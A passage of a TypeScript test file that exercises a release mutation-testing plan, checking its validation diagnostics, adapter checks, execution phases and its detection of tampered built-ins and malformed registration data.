      const registryFixtureRoot = registerFixtureMutation(registryFixturePlan, "mutation.registry-evaluator", {
        mode: "first",
        source: registryFixtureSource,
        needle: "clean",
        replacement: "mutant",
        expectedOccurrences: 1,
        witness: { kind: "token", anchor: "clean", before: 1, after: 0 }
      });
      if (invocationKind === "registry.evaluator") {
        registryFixturePlan.registerCase({
          id: "case.registry-evaluator",
          root: registryFixtureRoot,
          checks: [
            {
              invoke: {
                kind: "registry.evaluator",
                baseline: registryFixtureSource,
                mutant: registryFixtureRoot
              },
              expectation
            }
          ]
        });
      } else {
        registryFixturePlan.registerCase({
          id: "case.registry-evaluator",
          root: registryFixtureRoot,
          checks: [
            {
              invoke: {
                kind: "fixture.throw",
                baseline: registryFixtureSource,
                mutant: registryFixtureRoot,
                message: "registry cross-pair fixture"
              },
              expectation
            }
          ]
        });
      }
      return registryFixturePlan;
    };

    const registryIncludesDriftPlan = createRegistryEvaluatorPlan();
    expect(registryIncludesDriftPlan.seal()).toEqual([]);
    const ambientStringIncludesDescriptor = Object.getOwnPropertyDescriptor(String.prototype, "includes");
    if (
      ambientStringIncludesDescriptor === undefined ||
      !("value" in ambientStringIncludesDescriptor) ||
      typeof ambientStringIncludesDescriptor.value !== "function"
    ) {
      throw new ambientErrorConstructor("missing String.prototype.includes descriptor control");
    }
    const ambientStringIncludes = ambientStringIncludesDescriptor.value as (
      this: string,
      searchString: string,
      position?: number
    ) => boolean;
    let registryIncludesDriftCalls = 0;
    let registryIncludesDriftMessage = "";
    let registryIncludesDriftRestored = false;
    try {
      Object.defineProperty(String.prototype, "includes", {
        configurable: ambientStringIncludesDescriptor.configurable,
        enumerable: ambientStringIncludesDescriptor.enumerable,
        value: function (this: string, searchString: string, position?: number): boolean {
          return Reflect.apply(ambientStringIncludes, this, [searchString, position]) as boolean;
        },
        writable: ambientStringIncludesDescriptor.writable
      });
      try {
        registryIncludesDriftPlan.execute({
          registryEvaluatorProblems: () => {
            registryIncludesDriftCalls++;
            return [];
          }
        });
      } catch (error) {
        registryIncludesDriftMessage = error instanceof ambientErrorConstructor ? error.message : String(error);
      }
    } finally {
      Object.defineProperty(String.prototype, "includes", ambientStringIncludesDescriptor);
      registryIncludesDriftRestored = true;
    }
    expect(registryIncludesDriftMessage).toBe("release mutation ambient intrinsic drift");
    expect(registryIncludesDriftRestored).toBe(true);
    expect(registryIncludesDriftCalls).toBe(0);
    expect(registryIncludesDriftPlan.phase).toBe("sealed");
    expect(registryIncludesDriftPlan.caseExecutions).toBe(0);
    expect(registryIncludesDriftPlan.expectationExecutions).toBe(0);

    const registryPositivePlan = createRegistryEvaluatorPlan();
    expect(registryPositivePlan.seal()).toEqual([]);
    const registryPositiveCalls: string[] = [];
    registryPositivePlan.execute({
      registryEvaluatorProblems: (source) => {
        registryPositiveCalls.push(source);
        return source === "registry-clean" ? [] : [RELEASE_MUTATION_REGISTRY_PROBLEM];
      }
    });
    expect(registryPositiveCalls).toEqual(["registry-clean", "registry-mutant"]);
    expect(registryPositivePlan.phase).toBe("executed");
    expect(registryPositivePlan.caseExecutions).toBe(1);
    expect(registryPositivePlan.expectationExecutions).toBe(1);

    const registryMissingAdapterPlan = createRegistryEvaluatorPlan();
    expect(registryMissingAdapterPlan.seal()).toEqual([]);
    expect(() => registryMissingAdapterPlan.execute()).toThrow(
      "registry.evaluator cases require exact release oracle adapters at execute"
    );
    expect(registryMissingAdapterPlan.phase).toBe("failed");
    expect(registryMissingAdapterPlan.caseExecutions).toBe(0);
    expect(registryMissingAdapterPlan.expectationExecutions).toBe(0);

    const registryExtraAdapterPlan = createRegistryEvaluatorPlan();
    expect(registryExtraAdapterPlan.seal()).toEqual([]);
    expect(() =>
      registryExtraAdapterPlan.execute({
        registryEvaluatorProblems: () => [],
        extra: true
      } as never)
    ).toThrow("release oracle adapters must contain only an enumerable registryEvaluatorProblems data function");
    expect(registryExtraAdapterPlan.phase).toBe("failed");
    expect(registryExtraAdapterPlan.caseExecutions).toBe(0);
    expect(registryExtraAdapterPlan.expectationExecutions).toBe(0);

    let registryAdapterGetterCalls = 0;
    const registryAccessorAdapter = {};
    Object.defineProperty(registryAccessorAdapter, "registryEvaluatorProblems", {
      enumerable: true,
      get: () => {
        registryAdapterGetterCalls++;
        return () => [];
      }
    });
    const registryAccessorAdapterPlan = createRegistryEvaluatorPlan();
    expect(registryAccessorAdapterPlan.seal()).toEqual([]);
    expect(() => registryAccessorAdapterPlan.execute(registryAccessorAdapter as never)).toThrow(
      "release oracle adapters must contain only an enumerable registryEvaluatorProblems data function"
    );
    expect(registryAdapterGetterCalls).toBe(0);
    expect(registryAccessorAdapterPlan.phase).toBe("failed");
    expect(registryAccessorAdapterPlan.caseExecutions).toBe(0);
    expect(registryAccessorAdapterPlan.expectationExecutions).toBe(0);

    const registryDirtyBaselinePlan = createRegistryEvaluatorPlan();
    expect(registryDirtyBaselinePlan.seal()).toEqual([]);
    const registryDirtyBaselineCalls: string[] = [];
    expect(() =>
      registryDirtyBaselinePlan.execute({
        registryEvaluatorProblems: (source) => {
          registryDirtyBaselineCalls.push(source);
          return [RELEASE_MUTATION_REGISTRY_PROBLEM];
        }
      })
    ).toThrow(/found a problem in the clean baseline/);
    expect(registryDirtyBaselineCalls).toEqual(["registry-clean", "registry-mutant"]);
    expect(registryDirtyBaselinePlan.phase).toBe("failed");
    expect(registryDirtyBaselinePlan.caseExecutions).toBe(1);
    expect(registryDirtyBaselinePlan.expectationExecutions).toBe(1);

    const registryMissingMutantProblemPlan = createRegistryEvaluatorPlan();
    expect(registryMissingMutantProblemPlan.seal()).toEqual([]);
    const registryMissingMutantProblemCalls: string[] = [];
    expect(() =>
      registryMissingMutantProblemPlan.execute({
        registryEvaluatorProblems: (source) => {
          registryMissingMutantProblemCalls.push(source);
          return [];
        }
      })
    ).toThrow(/missed the exact mutant problem/);
    expect(registryMissingMutantProblemCalls).toEqual(["registry-clean", "registry-mutant"]);
    expect(registryMissingMutantProblemPlan.phase).toBe("failed");
    expect(registryMissingMutantProblemPlan.caseExecutions).toBe(1);
    expect(registryMissingMutantProblemPlan.expectationExecutions).toBe(1);

    const registryUnknownProblemPlan = createRegistryEvaluatorPlan();
    expect(registryUnknownProblemPlan.seal()).toEqual([]);
    const registryUnknownProblemCalls: string[] = [];
    expect(() =>
      registryUnknownProblemPlan.execute({
        registryEvaluatorProblems: (source) => {
          registryUnknownProblemCalls.push(source);
          return ["unknown.registry-problem"];
        }
      })
    ).toThrow("registry.evaluator baseline result contains an unknown problem identity");
    expect(registryUnknownProblemCalls).toEqual(["registry-clean"]);
    expect(registryUnknownProblemPlan.phase).toBe("failed");
    expect(registryUnknownProblemPlan.caseExecutions).toBe(1);
    expect(registryUnknownProblemPlan.expectationExecutions).toBe(0);

    const registryDuplicateProblemPlan = createRegistryEvaluatorPlan();
    expect(registryDuplicateProblemPlan.seal()).toEqual([]);
    expect(() =>
      registryDuplicateProblemPlan.execute({
        registryEvaluatorProblems: (source) =>
          source === "registry-clean" ? [] : [RELEASE_MUTATION_REGISTRY_PROBLEM, RELEASE_MUTATION_REGISTRY_PROBLEM]
      })
    ).toThrow("registry.evaluator mutant result contains a duplicate problem identity");
    expect(registryDuplicateProblemPlan.phase).toBe("failed");
    expect(registryDuplicateProblemPlan.caseExecutions).toBe(1);
    expect(registryDuplicateProblemPlan.expectationExecutions).toBe(0);

    const sparseRegistryResult = Array<string>(1);
    const registrySparseResultPlan = createRegistryEvaluatorPlan();
    expect(registrySparseResultPlan.seal()).toEqual([]);
    expect(() =>
      registrySparseResultPlan.execute({
        registryEvaluatorProblems: (source) => (source === "registry-clean" ? [] : sparseRegistryResult)
      })
    ).toThrow(/registry\.evaluator mutant result must be a dense built-in string array/);
    expect(registrySparseResultPlan.phase).toBe("failed");
    expect(registrySparseResultPlan.caseExecutions).toBe(1);
    expect(registrySparseResultPlan.expectationExecutions).toBe(0);

    let registryResultGetterCalls = 0;
    const accessorRegistryResult: string[] = [];
    Object.defineProperty(accessorRegistryResult, "0", {
      enumerable: true,
      get: () => {
        registryResultGetterCalls++;
        return RELEASE_MUTATION_REGISTRY_PROBLEM;
      }
    });
    const registryAccessorResultPlan = createRegistryEvaluatorPlan();
    expect(registryAccessorResultPlan.seal()).toEqual([]);
    expect(() =>
      registryAccessorResultPlan.execute({
        registryEvaluatorProblems: (source) => (source === "registry-clean" ? [] : accessorRegistryResult)
      })
    ).toThrow(/registry\.evaluator mutant result must be a dense built-in string array/);
    expect(registryResultGetterCalls).toBe(0);
    expect(registryAccessorResultPlan.phase).toBe("failed");
    expect(registryAccessorResultPlan.caseExecutions).toBe(1);
    expect(registryAccessorResultPlan.expectationExecutions).toBe(0);

    const customRegistryResult: string[] = [];
    Object.defineProperty(customRegistryResult, "custom", { enumerable: true, value: true });
    const registryCustomResultPlan = createRegistryEvaluatorPlan();
    expect(registryCustomResultPlan.seal()).toEqual([]);
    expect(() =>
      registryCustomResultPlan.execute({
        registryEvaluatorProblems: (source) => (source === "registry-clean" ? [] : customRegistryResult)
      })
    ).toThrow(/registry\.evaluator mutant result must be a dense built-in string array/);
    expect(registryCustomResultPlan.phase).toBe("failed");
    expect(registryCustomResultPlan.caseExecutions).toBe(1);
    expect(registryCustomResultPlan.expectationExecutions).toBe(0);

    const registryThenableResultPlan = createRegistryEvaluatorPlan();
    const registryThenProperty = ["th", "en"].join("");
    expect(registryThenableResultPlan.seal()).toEqual([]);
    expect(() =>
      registryThenableResultPlan.execute({
        registryEvaluatorProblems: (source) =>
          (source === "registry-clean" ? [] : { [registryThenProperty]: () => undefined }) as never
      })
    ).toThrow(/registry\.evaluator mutant result must be a dense built-in string array/);
    expect(registryThenableResultPlan.phase).toBe("failed");
    expect(registryThenableResultPlan.caseExecutions).toBe(1);
    expect(registryThenableResultPlan.expectationExecutions).toBe(0);

    const registryFixtureProblemPlan = createRegistryEvaluatorPlan({
      id: "expectation.registry-fixture-problem",
      kind: "problem",
      problem: "fixture.mutant-threw"
    });
    const registryFixtureProblemDiagnostics = registryFixtureProblemPlan.seal();
    expect(registryFixtureProblemDiagnostics.filter((problem) => problem.startsWith("[expectation."))).toEqual([
      "[expectation.problem] case.registry-evaluator: registry.evaluator requires its exact MCP Registry problem identity"
    ]);

    const registryValueExpectationPlan = createRegistryEvaluatorPlan({
      id: "expectation.registry-value",
      kind: "equal",
      value: "registry-mutant"
    });
    const registryValueExpectationDiagnostics = registryValueExpectationPlan.seal();
    expect(registryValueExpectationDiagnostics.filter((problem) => problem.startsWith("[expectation."))).toEqual([
      "[expectation.type] case.registry-evaluator: registry.evaluator requires exact problem expectations"
    ]);

    const fixtureRegistryProblemPlan = createRegistryEvaluatorPlan(
      {
        id: "expectation.fixture-registry-problem",
        kind: "problem",
        problem: RELEASE_MUTATION_REGISTRY_PROBLEM
      },
      "fixture.throw"
    );
    const fixtureRegistryProblemDiagnostics = fixtureRegistryProblemPlan.seal();
    expect(fixtureRegistryProblemDiagnostics.filter((problem) => problem.startsWith("[expectation."))).toEqual([
      "[expectation.problem] case.registry-evaluator: fixture.throw requires its exact fixture problem identity"
    ]);

    const topologyPlan = new ReleaseMutationPlan({
      total: 2,
      first: 2,
      all: 0,
      cases: 1,
      expectations: 1,
      roots: 1,
      dependencyOnly: 1
    });
    const topologySource = topologyPlan.registerSource("fixture.topology", "alpha beta");
    const topologyFirstRoot = registerFixtureMutation(topologyPlan, "mutation.topology-first", {
      mode: "first",
      source: topologySource,
      needle: "alpha",
      replacement: "omega",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "alpha", before: 1, after: 0 }
    });
    const topologySecondRoot = registerFixtureMutation(topologyPlan, "mutation.topology-second", {
      mode: "first",
      source: topologySource,
      needle: "beta",
      replacement: "delta",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "beta", before: 1, after: 0 }
    });
    topologyPlan.registerCase({
      id: "case.topology-first",
      root: topologyFirstRoot,
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: topologySource, mutant: topologyFirstRoot },
          expectation: { id: "expectation.topology-first", kind: "equal", value: "omega beta" }
        }
      ]
    });
    topologyPlan.registerCase({
      id: "case.topology-second",
      root: topologySecondRoot,
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: topologySource, mutant: topologySecondRoot },
          expectation: { id: "expectation.topology-second", kind: "equal", value: "alpha delta" }
        }
      ]
    });
    expect(topologyPlan.seal()).toEqual([
      "[inventory.mismatch] plan: expected 2 total (2 first / 0 all), 1 cases / 1 expectations / 1 roots / 1 dependency-only, found 2 total (2 first / 0 all), 2 cases / 2 expectations / 2 roots / 0 dependency-only"
    ]);
    expect(topologyPlan.phase).toBe("rejected");
    expect(topologyPlan.caseExecutions).toBe(0);

    const partialTopologyPlan = new ReleaseMutationPlan({ total: 1, first: 1, all: 0, cases: 1 } as never);
    expect(partialTopologyPlan.seal()).toContain(
      "[inventory.invalid] plan: expected inventory must be one exact total/first/all record with either zero or all topology fields"
    );
    expect(partialTopologyPlan.phase).toBe("rejected");

    const notEqualDifferentialPlan = new ReleaseMutationPlan({ total: 1, first: 1, all: 0 });
    const notEqualDifferentialSource = notEqualDifferentialPlan.registerSource(
      "fixture.not-equal-differential",
      "alpha"
    );
    const notEqualDifferentialRoot = registerFixtureMutation(
      notEqualDifferentialPlan,
      "mutation.not-equal-differential",
      {
        mode: "first",
        source: notEqualDifferentialSource,
        needle: "alpha",
        replacement: "omega",
        expectedOccurrences: 1,
        witness: { kind: "token", anchor: "alpha", before: 1, after: 0 }
      }
    );
    notEqualDifferentialPlan.registerCase({
      id: "case.not-equal-differential",
      root: notEqualDifferentialRoot,
      checks: [
        {
          invoke: {
            kind: "fixture.text",
            baseline: notEqualDifferentialSource,
            mutant: notEqualDifferentialRoot
          },
          expectation: {
            id: "expectation.not-equal-differential",
            kind: "not-equal",
            value: "forbidden"
          }
        }
      ]
    });
    expect(notEqualDifferentialPlan.seal()).toEqual([]);
    expect(() => notEqualDifferentialPlan.execute()).toThrow(
      /^release mutation case case\.not-equal-differential expectation expectation\.not-equal-differential failed \(not-equal\)$/u
    );
    expect(notEqualDifferentialPlan.phase).toBe("failed");
    expect(notEqualDifferentialPlan.caseExecutions).toBe(1);

    const regexDifferentialPlan = new ReleaseMutationPlan({ total: 1, first: 1, all: 0 });
    const regexDifferentialSource = regexDifferentialPlan.registerSource("fixture.regex-differential", "omega alpha");
    const regexDifferentialRoot = registerFixtureMutation(regexDifferentialPlan, "mutation.regex-differential", {
      mode: "first",
      source: regexDifferentialSource,
      needle: "alpha",
      replacement: "beta",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "alpha", before: 1, after: 0 }
    });
    regexDifferentialPlan.registerCase({
      id: "case.regex-differential",
      root: regexDifferentialRoot,
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: regexDifferentialSource, mutant: regexDifferentialRoot },
          expectation: {
            id: "expectation.regex-differential",
            kind: "regex",
            regex: "fixture.omega-token"
          }
        }
      ]
    });
    expect(regexDifferentialPlan.seal()).toEqual([]);
    expect(() => regexDifferentialPlan.execute()).toThrow(
      /^release mutation case case\.regex-differential expectation expectation\.regex-differential failed \(regex\)$/u
    );
    expect(regexDifferentialPlan.phase).toBe("failed");
    expect(regexDifferentialPlan.caseExecutions).toBe(1);

    const failurePlan = new ReleaseMutationPlan({ total: 2, first: 2, all: 0 });
    const failureSource = failurePlan.registerSource("fixture.failure", "alpha beta");
    const failureFirst = registerFixtureMutation(failurePlan, "mutation.failure-first", {
      mode: "first",
      source: failureSource,
      needle: "alpha",
      replacement: "omega",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "alpha", before: 1, after: 0 }
    });
    const failureLater = registerFixtureMutation(failurePlan, "mutation.failure-later", {
      mode: "first",
      source: failureSource,
      needle: "beta",
      replacement: "delta",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "beta", before: 1, after: 0 }
    });
    failurePlan.registerCase({
      id: "case.failure-first",
      root: failureFirst,
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: failureSource, mutant: failureFirst },
          expectation: { id: "expectation.failure-first-pass", kind: "equal", value: "omega beta" }
        },
        {
          invoke: { kind: "fixture.text", baseline: failureSource, mutant: failureFirst },
          expectation: { id: "expectation.failure-first-stop", kind: "equal", value: "wrong" }
        }
      ]
    });
    failurePlan.registerCase({
      id: "case.failure-later",
      root: failureLater,
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: failureSource, mutant: failureLater },
          expectation: { id: "expectation.failure-later", kind: "equal", value: "alpha delta" }
        }
      ]
    });
    expect(failurePlan.seal()).toEqual([]);
    expect(() => failurePlan.execute()).toThrow(
      /case case.failure-first expectation expectation.failure-first-stop failed/
    );
    expect(failurePlan.phase).toBe("failed");
    expect(failurePlan.caseExecutions).toBe(1);
    expect(failurePlan.expectationExecutions).toBe(2);

    const missingProblemPlan = new ReleaseMutationPlan({ total: 1, first: 1, all: 0 });
    const missingProblemSource = missingProblemPlan.registerSource("fixture.missing-problem", "alpha");
    const missingProblemRoot = registerFixtureMutation(missingProblemPlan, "mutation.missing-problem", {
      mode: "first",
      source: missingProblemSource,
      needle: "alpha",
      replacement: "beta",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "alpha", before: 1, after: 0 }
    });
    missingProblemPlan.registerCase({
      id: "case.missing-problem",
      root: missingProblemRoot,
      checks: [
        {
          invoke: {
            kind: "fixture.throw",
            baseline: missingProblemSource,
            mutant: missingProblemRoot,
            message: "synthetic missing problem"
          },
          expectation: {
            id: "expectation.missing-problem",
            kind: "problem",
            problem: "fixture.mutant-threw"
          }
        }
      ]
    });
    expect(missingProblemPlan.seal()).toEqual([]);
    expect(() => missingProblemPlan.execute()).toThrow(/missed an exact problem/);
    expect(missingProblemPlan.phase).toBe("failed");
    expect(missingProblemPlan.caseExecutions).toBe(1);

    const foreignPlan = new ReleaseMutationPlan();
    const foreignSource = foreignPlan.registerSource("fixture.foreign", "alpha");
    const invalidPlan = new ReleaseMutationPlan({ total: 2, first: 1, all: 1 });
    const invalidEmptySource = invalidPlan.registerSource("fixture.empty", "");
    const invalidIdSource = invalidPlan.registerSource("fixture..invalid", "alpha");
    const duplicateSource = invalidPlan.registerSource("fixture.duplicate", "alpha");
    invalidPlan.registerSource("fixture.duplicate", "beta");
    const invalidMode = invalidPlan.registerMutation("mutation.invalid-mode", {
      mode: "sideways",
      source: duplicateSource,
      needle: "alpha",
      replacement: "omega",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "alpha", before: 1, after: 0 }
    } as never);
    registerFixtureMutation(invalidPlan, "mutation.foreign-source", {
      mode: "first",
      source: foreignSource,
      needle: "alpha",
      replacement: "omega",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "alpha", before: 1, after: 0 }
    });
    registerFixtureMutation(invalidPlan, "mutation.missing-cardinality", {
      mode: "first",
      source: duplicateSource,
      needle: "missing",
      replacement: "omega",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "missing", before: 1, after: 0 }
    });
    registerFixtureMutation(invalidPlan, "mutation.noop", {
      mode: "first",
      source: duplicateSource,
      needle: "alpha",
      replacement: "alpha",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "alpha", before: 1, after: 0 }
    });
    invalidPlan.registerCase({
      id: "case.invalid-mode",
      root: invalidMode,
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: duplicateSource, mutant: invalidMode },
          expectation: { id: "expectation.invalid-mode", kind: "equal", value: "omega" }
        }
      ]
    });
    invalidPlan.registerCase({
      id: "case.source-root",
      root: invalidEmptySource,
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: invalidIdSource, mutant: invalidEmptySource },
          expectation: { id: "expectation.source-root", kind: "equal", value: "omega" }
        }
      ]
    } as never);
    invalidPlan.registerCase({
      id: "case.forged-root",
      root: {},
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: duplicateSource, mutant: {} },
          expectation: { id: "expectation.forged-root", kind: "equal", value: "omega" }
        }
      ]
    } as never);
    const invalidDiagnostics = invalidPlan.seal();
    expect(invalidDiagnostics).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/^\[inventory.mismatch\]/),
        expect.stringMatching(/^\[source.empty\]/),
        expect.stringMatching(/^\[source.id\]/),
        expect.stringMatching(/^\[source.duplicate\]/),
        expect.stringMatching(/^\[mutation.mode\]/),
        expect.stringMatching(/^\[dependency.handle\]/),
        expect.stringMatching(/^\[mutation.cardinality\]/),
        expect.stringMatching(/^\[mutation.noop\]/),
        expect.stringMatching(/^\[case.root\]/),
        expect.stringMatching(/^\[mutation.orphan\]/)
      ])
    );
    expect(invalidPlan.phase).toBe("rejected");
    expect(invalidPlan.caseExecutions).toBe(0);
    expect(() => invalidPlan.execute()).toThrow(/requires sealed state; found rejected/);

    const baselinePlan = new ReleaseMutationPlan({ total: 2, first: 2, all: 0 });
    const baselineReplacementSource = baselinePlan.registerSource("fixture.baseline-replacement", "seed");
    const baselineTarget = baselinePlan.registerSource("fixture.baseline-target", "slot");
    const baselineReplacement = registerFixtureMutation(baselinePlan, "mutation.baseline-replacement", {
      mode: "first",
      source: baselineReplacementSource,
      needle: "seed",
      replacement: "omega",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "seed", before: 1, after: 0 }
    });
    const baselineRoot = registerFixtureMutation(baselinePlan, "mutation.baseline-root", {
      mode: "first",
      source: baselineTarget,
      needle: "slot",
      replacement: baselineReplacement,
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "slot", before: 1, after: 0 }
    });
    baselinePlan.registerCase({
      id: "case.baseline-replacement",
      root: baselineRoot,
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: baselineReplacement, mutant: baselineRoot },
          expectation: { id: "expectation.baseline-replacement", kind: "equal", value: "omega" }
        }
      ]
    });
    expect(baselinePlan.seal()).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/^\[case.baseline\].*source lineage/),
        expect.stringMatching(/^\[mutation.orphan\]/)
      ])
    );

    const equalOutputPlan = new ReleaseMutationPlan({ total: 2, first: 2, all: 0 });
    const equalOutputSource = equalOutputPlan.registerSource("fixture.equal-output", "alpha");
    const equalOutputParent = registerFixtureMutation(equalOutputPlan, "mutation.equal-output-parent", {
      mode: "first",
      source: equalOutputSource,
      needle: "alpha",
      replacement: "omega",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "alpha", before: 1, after: 0 }
    });
    const equalOutputRoot = registerFixtureMutation(equalOutputPlan, "mutation.equal-output-root", {
      mode: "first",
      source: equalOutputParent,
      needle: "omega",
      replacement: "alpha",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "omega", before: 1, after: 0 }
    });
    equalOutputPlan.registerCase({
      id: "case.equal-output",
      root: equalOutputRoot,
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: equalOutputSource, mutant: equalOutputRoot },
          expectation: { id: "expectation.equal-output", kind: "equal", value: "alpha" }
        }
      ]
    });
    expect(equalOutputPlan.seal()).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/^\[case.baseline\].*materializes to the mutant root output/),
        expect.stringMatching(/^\[mutation.orphan\]/)
      ])
    );

    const caseValidationPlan = new ReleaseMutationPlan({ total: 2, first: 2, all: 0 });
    const caseValidationSource = caseValidationPlan.registerSource("fixture.case-validation", "alpha beta");
    const duplicateSemanticRoot = registerFixtureMutation(caseValidationPlan, "mutation.duplicate-semantic", {
      mode: "first",
      source: caseValidationSource,
      needle: "alpha",
      replacement: "omega",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "alpha", before: 1, after: 0 }
    });
    const incompatibleRoot = registerFixtureMutation(caseValidationPlan, "mutation.incompatible", {
      mode: "first",
      source: caseValidationSource,
      needle: "beta",
      replacement: "omega",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "beta", before: 1, after: 0 }
    });
    caseValidationPlan.registerCase({
      id: "case.duplicate-semantic",
      root: duplicateSemanticRoot,
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: caseValidationSource, mutant: duplicateSemanticRoot },
          expectation: { id: "expectation.duplicate-semantic-a", kind: "equal", value: "omega beta" }
        },
        {
          invoke: { kind: "fixture.text", baseline: caseValidationSource, mutant: duplicateSemanticRoot },
          expectation: { id: "expectation.duplicate-semantic-b", kind: "equal", value: "omega beta" }
        }
      ]
    });
    caseValidationPlan.registerCase({
      id: "case.duplicate-root",
      root: duplicateSemanticRoot,
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: caseValidationSource, mutant: duplicateSemanticRoot },
          expectation: { id: "expectation.duplicate-root", kind: "not-equal", value: "alpha beta" }
        }
      ]
    });
    caseValidationPlan.registerCase({
      id: "case.incompatible",
      root: incompatibleRoot,
      checks: [
        {
          invoke: {
            kind: "fixture.throw",
            baseline: caseValidationSource,
            mutant: incompatibleRoot,
            message: "synthetic incompatible expectation"
          },
          expectation: { id: "expectation.incompatible", kind: "equal", value: "alpha omega" }
        }
      ]
    } as never);
    const caseValidationDiagnostics = caseValidationPlan.seal();
    expect(caseValidationDiagnostics).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/^\[expectation.redundant\]/),
        expect.stringMatching(/^\[case.root\]/),
        expect.stringMatching(/^\[expectation.type\]/),
        expect.stringMatching(/^\[mutation.orphan\]/)
      ])
    );
    expect(caseValidationDiagnostics.filter((problem) => problem.startsWith("[expectation.type]"))).toEqual([
      "[expectation.type] case.incompatible: fixture.throw requires exact problem expectations"
    ]);

    const malformedCheckPlan = new ReleaseMutationPlan({
      total: 1,
      first: 1,
      all: 0,
      cases: 1,
      expectations: 1,
      roots: 1,
      dependencyOnly: 0
    });
    const malformedCheckSource = malformedCheckPlan.registerSource("fixture.malformed-check", "alpha");
    const malformedCheckRoot = registerFixtureMutation(malformedCheckPlan, "mutation.malformed-check", {
      mode: "first",
      source: malformedCheckSource,
      needle: "alpha",
      replacement: "omega",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "alpha", before: 1, after: 0 }
    });
    malformedCheckPlan.registerCase({
      id: "case.malformed-check",
      root: malformedCheckRoot,
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: malformedCheckSource, mutant: malformedCheckRoot }
        }
      ]
    } as never);
    expect(malformedCheckPlan.seal()).toEqual(
      expect.arrayContaining([expect.stringMatching(/^\[check.shape\]/), expect.stringMatching(/^\[mutation.orphan\]/)])
    );
    expect(malformedCheckPlan.caseExecutions).toBe(0);
    expect(malformedCheckPlan.expectationExecutions).toBe(0);
    expect(() => malformedCheckPlan.execute()).toThrow(/requires sealed state; found rejected/);

    const secondBaselinePlan = new ReleaseMutationPlan({
      total: 2,
      first: 2,
      all: 0,
      cases: 1,
      expectations: 2,
      roots: 1,
      dependencyOnly: 1
    });
    const secondBaselineSource = secondBaselinePlan.registerSource("fixture.second-baseline", "alpha");
    const secondBaselineParent = registerFixtureMutation(secondBaselinePlan, "mutation.second-baseline-parent", {
      mode: "first",
      source: secondBaselineSource,
      needle: "alpha",
      replacement: "omega",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "alpha", before: 1, after: 0 }
    });
    const secondBaselineRoot = registerFixtureMutation(secondBaselinePlan, "mutation.second-baseline-root", {
      mode: "first",
      source: secondBaselineParent,
      needle: "omega",
      replacement: "alpha",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "omega", before: 1, after: 0 }
    });
    secondBaselinePlan.registerCase({
      id: "case.second-baseline",
      root: secondBaselineRoot,
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: secondBaselineParent, mutant: secondBaselineRoot },
          expectation: { id: "expectation.second-baseline-first", kind: "equal", value: "alpha" }
        },
        {
          invoke: { kind: "fixture.text", baseline: secondBaselineSource, mutant: secondBaselineRoot },
          expectation: { id: "expectation.second-baseline-second", kind: "equal", value: "alpha" }
        }
      ]
    });
    expect(secondBaselinePlan.seal()).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/^\[case.baseline\].*materializes to the mutant root output/),
        expect.stringMatching(/^\[mutation.orphan\]/)
      ])
    );
    expect(secondBaselinePlan.caseExecutions).toBe(0);
    expect(secondBaselinePlan.expectationExecutions).toBe(0);
    expect(() => secondBaselinePlan.execute()).toThrow(/requires sealed state; found rejected/);

    const dataPlan = new ReleaseMutationPlan();
    let getterCalls = 0;
    const getterRegistration = {};
    Object.defineProperty(getterRegistration, "mode", {
      enumerable: true,
      get: () => {
        getterCalls++;
        return "first";
      }
    });
    const cyclicRegistration: Record<string, unknown> = {};
    cyclicRegistration.self = cyclicRegistration;
    const sparseRegistration: unknown[] = [];
    sparseRegistration.length = 2;
    const thenableRegistration: Record<string, unknown> = {};
    const thenProperty = ["th", "en"].join("");
    Object.defineProperty(thenableRegistration, thenProperty, {
      enumerable: true,
      value: () => undefined
    });
    const deepRegistration: { next?: unknown } = {};
    let deepCursor = deepRegistration;
    for (let depth = 0; depth < 70; depth++) {
      const next: { next?: unknown } = {};
      deepCursor.next = next;
      deepCursor = next;
    }
    dataPlan.registerMutation("mutation.data-function", (() => undefined) as never);
    dataPlan.registerMutation("mutation.data-accessor", getterRegistration as never);
    dataPlan.registerMutation("mutation.data-prototype", new Date(0) as never);
    dataPlan.registerMutation("mutation.data-cycle", cyclicRegistration as never);
    dataPlan.registerMutation("mutation.data-thenable", thenableRegistration as never);
    dataPlan.registerMutation("mutation.data-array", sparseRegistration as never);
    dataPlan.registerMutation("mutation.data-depth", deepRegistration as never);
    const dataDiagnostics = dataPlan.seal();
    expect(getterCalls).toBe(0);
    expect(dataDiagnostics).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/^\[data.function\]/),
        expect.stringMatching(/^\[data.accessor\]/),
        expect.stringMatching(/^\[data.prototype\]/),
